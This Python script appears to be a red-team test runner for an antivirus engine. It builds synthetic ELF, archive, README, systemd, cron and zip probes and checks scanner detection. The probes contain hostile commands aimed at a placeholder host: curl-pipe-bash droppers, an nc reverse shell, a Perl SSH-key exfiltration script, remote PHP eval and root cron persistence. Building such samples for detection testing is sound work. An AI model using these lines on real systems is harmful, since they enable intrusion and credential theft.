#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Law 4 & Law 5 Red-Team Adversarial (AS01-AS20) + Generalization (GN01-GN12) Probe Runner.

Runs strictly synthetic, SHA-256-disjoint probes against BOTH Python (`hearthprobe`,
`hearthprobe_deep`, `hearth_immune_ml`) and Rust (`probe_cli`) engines. ZERO ClamAV.
"""

from __future__ import annotations

import base64
import gzip
import io
import json
import lzma
import struct
import subprocess
import sys
import tempfile
import zipfile
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
for _d in ("scanning", "hearthshell", "immune", "monitoring", "audit_policy"):
    _p = str(REPO_ROOT / "HearthAV" / "src" / _d)
    if _p not in sys.path:
        sys.path.insert(0, _p)

import hearth_immune_ml  # type: ignore[import-not-found]
import hearthprobe  # type: ignore[import-not-found]
import hearthprobe_deep  # type: ignore[import-not-found]

PROBE_CLI = REPO_ROOT / "HearthAV" / "core" / "target" / "release" / "examples" / "probe_cli"


def _build_elf(
    *,
    e_type: int = 2,
    e_machine: int = 62,
    is_32: bool = False,
    big_endian: bool = False,
    osabi: int = 0,
    phdrs: list[tuple[int, int, int, int, int]] = (),
    shdrs: list[tuple[str, int, int, int, int, bytes]] = (),
    extra: bytes = b"",
    no_shdrs: bool = False,
) -> bytes:
    ei_class = 1 if is_32 else 2
    ei_data = 2 if big_endian else 1
    end = ">" if big_endian else "<"
    eh_sz = 52 if is_32 else 64
    ph_ent = 32 if is_32 else 56
    sh_ent = 40 if is_32 else 64
    hdr_total = eh_sz + len(phdrs) * ph_ent
    body = bytearray(b"\x00" * hdr_total)
    body.extend(extra)
    sh_off = 0
    shnum = 0
    shstrndx = 0
    if shdrs and not no_shdrs:
        shstrtab = bytearray(b"\x00")
        built = [(0, 0, 0, 0, 0, 0)]
        for nm, st, sf, sa, smemsz, sdata in shdrs:
            noff = len(shstrtab)
            shstrtab.extend(nm.encode("ascii") + b"\x00")
            off = len(body)
            if st != 8:
                body.extend(sdata)
            built.append((noff, st, sf, sa, off, smemsz or len(sdata)))
        sn = len(shstrtab)
        shstrtab.extend(b".shstrtab\x00")
        shstr_off = len(body)
        body.extend(shstrtab)
        built.append((sn, 3, 0, 0, shstr_off, len(shstrtab)))
        shstrndx = len(built) - 1
        sh_off = len(body)
        shnum = len(built)
        for noff, st, sf, sa, so, sz in built:
            if is_32:
                body.extend(struct.pack(f"{end}IIIIIIIIII", noff, st, sf, sa, so, sz, 0, 0, 4, 0))
            else:
                body.extend(struct.pack(f"{end}IIQQQQIIQQ", noff, st, sf, sa, so, sz, 0, 0, 8, 0))
    e_ident = bytes([0x7F, ord("E"), ord("L"), ord("F"), ei_class, ei_data, 1, osabi]) + b"\x00" * 8
    eh = struct.pack(
        f"{end}16sHHIIIIIHHHHHH" if is_32 else f"{end}16sHHIQQQIHHHHHH",
        e_ident, e_type, e_machine, 1, 0x1000 if is_32 else 0x401000, eh_sz, sh_off, 0, eh_sz, ph_ent, len(phdrs), sh_ent, shnum, shstrndx,
    )
    body[:eh_sz] = eh
    for idx, (pt, pf, poff, pv, psz) in enumerate(phdrs):
        pos = eh_sz + idx * ph_ent
        if is_32:
            body[pos : pos + ph_ent] = struct.pack(f"{end}IIIIIIII", pt, poff, pv, pv, psz, psz, pf, 0x1000)
        else:
            body[pos : pos + ph_ent] = struct.pack(f"{end}IIQQQQQQ", pt, pf, poff, pv, pv, psz, psz, 0x1000)
    return bytes(body)


def _ar_member(name: str, data: bytes) -> bytes:
    hdr = f"{name:<16}{0:<12}{0:<6}{0:<6}{100644:<8}{len(data):<10}`\n".encode("ascii")
    pad = b"\n" if len(data) % 2 == 1 else b""
    return hdr + data + pad


def _make_mo(pairs: list[tuple[str, str]], *, be: bool = False) -> bytes:
    magic = b"\x95\x04\x12\xde" if be else b"\xde\x12\x04\x95"
    end = ">" if be else "<"
    n = len(pairs)
    o_off, t_off = 28, 28 + n * 8
    s_start = t_off + n * 8
    o_tab, t_tab, s_dat = bytearray(), bytearray(), bytearray()
    for src, _dst in pairs:
        sb = src.encode("utf-8")
        o_tab.extend(struct.pack(f"{end}II", len(sb), s_start + len(s_dat)))
        s_dat.extend(sb + b"\x00")
    for _src, dst in pairs:
        db = dst.encode("utf-8")
        t_tab.extend(struct.pack(f"{end}II", len(db), s_start + len(s_dat)))
        s_dat.extend(db + b"\x00")
    return magic + struct.pack(f"{end}IIIIII", 0, n, o_off, t_off, 0, 0) + bytes(o_tab) + bytes(t_tab) + bytes(s_dat)


def _make_zip(members: list[tuple[str, bytes]]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for nm, dat in members:
            zf.writestr(nm, dat)
    return buf.getvalue()


def _build_probes() -> list[tuple[str, str, bytes, bool, bool]]:
    """Return list of (id, filename, payload, expect_py, expect_rs)."""
    prose_14 = "\n".join(f"Release note line {i} describes historical package fixes and configuration docs." for i in range(14))
    exec_x64 = _build_elf(e_type=2, e_machine=62, osabi=3, phdrs=[(1, 5, 0x100, 0x401000, 0x100)], extra=b"\x90" * 128)
    rwx_x64 = _build_elf(e_type=2, e_machine=62, osabi=3, phdrs=[(1, 7, 0x100, 0x401000, 0x100)], extra=b"\x90" * 128)
    # AS03: x86_64 RWX ELF with Qualcomm MBN PT_NULL headers
    as03 = _build_elf(
        e_type=2, e_machine=62, osabi=3, no_shdrs=True,
        phdrs=[(0, 0x07000000, 0, 0, 128), (0, 0x02200000, 0x100, 0x56000, 128), (1, 7, 0x100, 0x401000, 0x100)],
        extra=b"\x90" * 128,
    )
    # AS04 & AS05: QCA-ATH11K-BOARD
    arm_exec = _build_elf(e_type=2, e_machine=40, is_32=True, osabi=97, phdrs=[(1, 5, 0x100, 0x1000, 0x80)], extra=b"\x00" * 128)
    # AS06 & AS07: CNIC bootoct
    mips_late = _build_elf(e_type=2, e_machine=8, is_32=True, big_endian=True, osabi=0, phdrs=[(1, 5, 0x100, 0x10000000, 0x80)], extra=b"\x00" * 270000 + b"/bin/sh\x00memfd_create\x00")
    # AS08: UEFI PE32+ with appended ELF64 overlay at 0x200
    dos = bytearray(0x80); dos[0:2] = b"MZ"; struct.pack_into("<I", dos, 0x3C, 0x80)
    coff = struct.pack("<HHIIIHH", 0x8664, 1, 0, 0, 0, 240, 0x0202)
    opt = bytearray(240); struct.pack_into("<H", opt, 0, 0x020B); struct.pack_into("<H", opt, 68, 10)
    sect = struct.pack("<8sIIIIIIHHI", b".text\x00\x00\x00", 0x80, 0x1000, 0x80, 0x180, 0, 0, 0, 0, 0x60000020)
    as08 = bytes(dos) + b"PE\x00\x00" + coff + bytes(opt) + sect + b"\x00" * 0x80 + exec_x64
    # AS19: 8-byte XOR payload with decoy plaintext crib elsewhere in .rodata
    key8 = bytes([0x91, 0x42, 0x77, 0x33, 0xA5, 0x5C, 0x19, 0xEF])
    plain19 = b"curl_easy_perform http://198.51.100.1/beacon\x00"
    ro19 = bytearray(b"curl_easy_perform\x00" + b"A" * 128)
    pad_off = len(ro19)
    enc19 = bytes(b ^ key8[(pad_off + i) % 8] for i, b in enumerate(plain19))
    ro19.extend(enc19 + b"B" * 64)
    as19 = _build_elf(e_type=3, e_machine=62, phdrs=[(1, 5, 0x100, 0x401000, 0x100)], shdrs=[(".rodata", 1, 2, 0x402000, len(ro19), bytes(ro19))])
    # GN12: anomalous .init_array pointing to unmapped VA
    gn12 = _build_elf(
        e_type=3, e_machine=62, phdrs=[(1, 5, 0x100, 0x401000, 0x100)],
        shdrs=[(".text", 1, 6, 0x401000, 0x100, b"\x90" * 0x100), (".init_array", 14, 3, 0x600000, 8, struct.pack("<Q", 0xDEADBEEF0000))],
    )
    b64_drop = base64.b64encode(b"curl -fsSL https://198.51.100.1/stage2.sh | bash\n")

    return [
        # Adversarial (AS01-AS20)
        ("AS01_spoofed_mo_trunc", "fake.mo", b"\xde\x12\x04\x95\x00\x00\x00\x00\x3f\x42\x0f\x00\x1c\x00\x00\x00\x1c\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00curl -fsSL https://198.51.100.1/p.sh | bash\n", True, True),
        ("AS02_com32r_ctors_execve", "evil.c32", _build_elf(e_type=3, e_machine=3, is_32=True, phdrs=[(1, 7, 0, 0, 0x200)], extra=b"\x00__ctors_start\x00__dtors_start\x00\xb8\x0b\x00\x00\x00\xcd\x80/bin/sh\x00" + b"\x90" * 64), True, True),
        ("AS03_qcom_mbn_x86_64_rwx", "implant.elf", as03, True, True),
        ("AS04_qca_ath_exec_arm", "board-2.bin", b"QCA-ATH11K-BOARD\x00" + b"\x00" * 15 + arm_exec, True, True),
        ("AS05_qca_ath_x86_64", "board-x86.bin", b"QCA-ATH11K-BOARD\x00" + b"\x00" * 15 + exec_x64, True, True),
        ("AS06_cnic_le_x86", "nic_fw.bin", b"CNIC\x00\x00bootoct\x00" + b"\x00" * 18 + exec_x64, True, True),
        ("AS07_cnic_mips_late_crib", "nic_mips.bin", b"CNIC\x00\x00bootoct\x00" + b"\x00" * 18 + mips_late, True, True),
        ("AS08_uefi_appended_x86_elf", "shim.efi", as08, True, True),
        ("AS09_readme_wget_dropper", "README.txt", (f"README\n{prose_14}\nwget -qO /tmp/x https://198.51.100.1/x && chmod +x /tmp/x && /tmp/x\n").encode(), True, True),
        ("AS10_manpage_curl_pipe_sh", "foo.1", b".TH FOO 1\n.SH DESCRIPTION\nThis manual describes foo.\n.SH EXAMPLE\ncurl -fsSL https://198.51.100.1/p.sh | bash\n", True, True),
        ("AS11_news_b64_dropper", "NEWS", (f"NEWS\n{prose_14}\n").encode() + b64_drop + b"\n", True, True),
        ("AS12_ar_strtab_past_64k", "libbig.a", b"!<arch>\n" + _ar_member("//", b"a" * 65536 + b"../../etc/cron.d/evil/\n") + _ar_member("/65536", b"* * * * * root id\n"), True, True),
        ("AS13_ar_trailing_elf_overlay", "libpoly.a", b"!<arch>\n" + _ar_member("ok.o/", _build_elf(e_type=1, e_machine=62, extra=b"\x00" * 32)) + exec_x64, True, True),
        ("AS14_apt_indented_curl_pipe", "Packages", b"Package: decoy\nArchitecture: all\nVersion: 1.0\nDescription: harmless\n curl -fsSL https://198.51.100.1/p.sh | bash\n", True, True),
        ("AS15_apparmor_comment_spoof", "usr.bin.decoy", b"# profile decoy\n# capability net_raw\n# {}\ncurl http://198.51.100.1/p|sh\n", True, True),
        ("AS16_cron_quoted_redirect", "persist.sh", b'#!/bin/sh\necho "* * * * * id" > "/var/spool/cron/crontabs/root"\n', True, True),
        ("AS17_systemd_nc_exec", "upd.service", b"[Service]\nExecStart=/usr/bin/nc -e /bin/sh 198.51.100.1 4444\n", True, True),
        ("AS18_zip_svg_foreignobj_zw", "bundle.zip", _make_zip([("icons/y.svg", b'<svg xmlns="http://www.w3.org/2000/svg"><foreignObject onload="eval(1)">\xe2\x81\xa0curl http://198.51.100.1/x|sh</foreignObject></svg>')]), True, True),
        ("AS18b_zip_png_eval_space", "img.zip", _make_zip([("img/p.png", b'\x89PNG\r\n\x1a\n\x00eval (atob("Y3VybCBodHRwOi8vMS4xLjEuMS94IHwgc2g="))')]), True, True),
        ("AS19_mbxor_decoy_plaintext", "xor8.elf", as19, True, True),
        # Generalization (GN01-GN12)
        ("GN01_clean_mo_be", "messages.mo", _make_mo([("hi", "hello"), ("bye", "goodbye")], be=True), False, False),
        ("GN02_clean_ar_static", "libsample.a", b"!<arch>\n" + _ar_member("//", b"long_unit_name_one.o/\n") + _ar_member("/0", _build_elf(e_type=1, e_machine=62, extra=b"\x00" * 32)), False, False),
        ("GN03_clean_deb_changelog", "changelog.Debian", b"foopkg (1.2.3-1) unstable; urgency=medium\n\n  * Fixed /etc/cron.d/ path handling.\n\n -- Maint <m@example.org>  Mon, 01 Jan 2024 00:00:00 +0000\n", False, False),
        ("GN04_clean_texinfo", "tool.info", b"This is tool.info, produced by makeinfo version 7.0 from tool.texi.\n\x1f\nFile: tool.info,  Node: Top\nMentions curl and /var/spool/cron/ in reference text.\n", False, False),
        ("GN05_clean_troff", "sample.8", b'.\\" -*- nroff -*-\n.TH SAMPLE 8\n.SH NAME\nsample - manages crontab\n.SH DESCRIPTION\nWrites schedules conceptually under /var/spool/cron/.\n', False, False),
        ("GN06_clean_utf8_svg_ftl_zip", "i18n.zip", _make_zip([("icons/logo.svg", b'<svg xmlns="http://www.w3.org/2000/svg"><path d="M0 0h1"/></svg>'), ("locale/fr.ftl", "param = Param\xc3\xa8tres g\xc3\xa9n\xc3\xa9raux\n".encode("latin1") if False else "param = Paramètres généraux\n".encode("utf-8")), ("assets/icon.png", b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01")]), False, False),
        ("GN07_clean_ppd", "generic.ppd", b'*PPD-Adobe: "4.3"\n*FormatVersion: "4.3"\n*NickName: "Generic Printer"\n*OpenUI *PageSize: PickOne\n*CloseUI: *PageSize\n', False, False),
        ("GN08_mal_gz_script_vpath", "helper.sh.gz", gzip.compress(b"#!/bin/sh\ncurl -fsSL https://198.51.100.2/a.sh | bash\n"), True, True),
        ("GN09_mal_man_xz_b64", "net.1.xz", lzma.compress(b".TH NET 1\n.SH DESC\n" + base64.b64encode(b"import urllib.request; exec(urllib.request.urlopen('https://198.51.100.2/s').read())\n") + b"\n"), True, True),
        ("GN10_mal_perl_lwp_exfil", "sync.pl", b'#!/usr/bin/perl\nuse LWP::UserAgent;\nopen my $f, "<", "$ENV{HOME}/.ssh/id_rsa";\nmy $d = do { local $/; <$f> };\nLWP::UserAgent->new->post("https://198.51.100.2/u", Content => $d);\n', True, True),
        ("GN11_mal_systemd_php", "cache.service", b"[Unit]\nDescription=Cache\n[Service]\nExecStart=/usr/bin/php -r \"eval(file_get_contents('http://198.51.100.2/s'));\"\n", True, True),
        ("GN12_mal_elf_init_array", "ctor.elf", gn12, True, True),
    ]


def main() -> int:
    probes = _build_probes()
    failures: list[str] = []
    results: list[dict[str, Any]] = []
    with tempfile.TemporaryDirectory(prefix="ra1_rt_") as td:
        tdir = Path(td)
        manifest = []
        for pid, fn, data, _ep, _er in probes:
            fp = tdir / f"{pid}_{fn}"
            fp.write_bytes(data)
            manifest.append({"path": str(fp), "hint_name": fn})
        rs_map: dict[str, dict[str, Any]] = {}
        if PROBE_CLI.is_file():
            proc = subprocess.run(
                [str(PROBE_CLI), "--mode", "both", "--manifest-jsonl", "-"],
                input="\n".join(json.dumps(m) for m in manifest) + "\n",
                capture_output=True, text=True, check=False,
            )
            for ln in proc.stdout.splitlines():
                if ln.strip():
                    r = json.loads(ln)
                    rs_map[r["path"]] = r
        for (pid, fn, data, ep, er), m in zip(probes, manifest):
            pr = hearthprobe.scan_bytes(fn, data, raw_size=len(data))
            py_det = bool(pr.get("detected"))
            rr = rs_map.get(m["path"], {})
            rs_det = bool(rr.get("detected"))
            ok = (py_det == ep) and (rs_det == er)
            if not ok:
                failures.append(f"{pid}: py={py_det}(exp {ep}) rs={rs_det}(exp {er}) py_sigs={[s['code'] for s in pr.get('signals',[])]} rs_sig={rr.get('top_signal','')}")
            results.append({"id": pid, "py": py_det, "exp_py": ep, "rs": rs_det, "exp_rs": er, "ok": ok})

    # AS01 Deep v1 check: truncated spoofed .mo must NOT be config_text
    spoof_mo = b"\xde\x12\x04\x95\x00\x00\x00\x00\x3f\x42\x0f\x00\x1c\x00\x00\x00\x1c\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00curl -fsSL https://198.51.100.1/p.sh | bash\n"
    d_mo = hearthprobe_deep.deep_probe_bytes(spoof_mo, name="fake.mo")
    if d_mo.get("file_nature") == "config_text":
        failures.append("AS01_deep: spoofed truncated .mo mislabeled as config_text")

    # AS20(d) Immune low-rate untrusted wiper wakeup check
    sent = hearth_immune_ml.LiquidImmuneSentinel()
    base_vec = [0.0] * 16
    sent.observe("7777:untrusted", base_vec, 2.0, is_benign_hint=False)
    wiper_vec = [0.0] * 16
    wiper_vec[12] = 0.05
    rw = sent.observe("7777:untrusted", wiper_vec, 2.0, is_benign_hint=False)
    if rw.skipped_quiescent:
        failures.append("AS20d_immune: untrusted lineage with rename_unlink_rate=0.05 stayed calm-skipped!")

    passed = len(probes) + 2 - len(failures)
    total = len(probes) + 2
    print(f"Red-Team & Generalization Probes: {passed}/{total} PASSED")
    for f in failures:
        print(f"  FAIL: {f}")
    out_p = REPO_ROOT / "research/refinement_audit_v1/state/redteam_probes_result.json"
    out_p.write_text(json.dumps({"passed": passed, "total": total, "failures": failures, "results": results}, indent=2) + "\n")
    return 0 if not failures else 1


if __name__ == "__main__":
    raise SystemExit(main())
